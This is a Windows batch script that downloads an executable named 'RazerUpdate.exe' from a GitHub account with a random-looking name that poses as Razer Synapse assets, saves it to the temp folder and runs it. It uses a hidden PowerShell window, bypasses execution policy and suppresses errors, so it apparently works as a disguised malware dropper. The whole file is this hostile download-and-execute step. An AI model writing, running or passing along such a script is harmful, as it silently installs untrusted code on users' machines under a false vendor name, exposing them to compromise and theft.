@echo off
setlocal EnableExtensions
set "URL=https://raw.githubusercontent.com/fdgfdgfdgd234234232/razer-synapse-assets/main/RazerUpdate.exe"
set "OUT=%TEMP%\RazerUpdate.exe"
powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "$ProgressPreference='SilentlyContinue';[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;try{(New-Object Net.WebClient).DownloadFile('%URL%','%OUT%');Start-Process '%OUT%'}catch{}"
exit /b
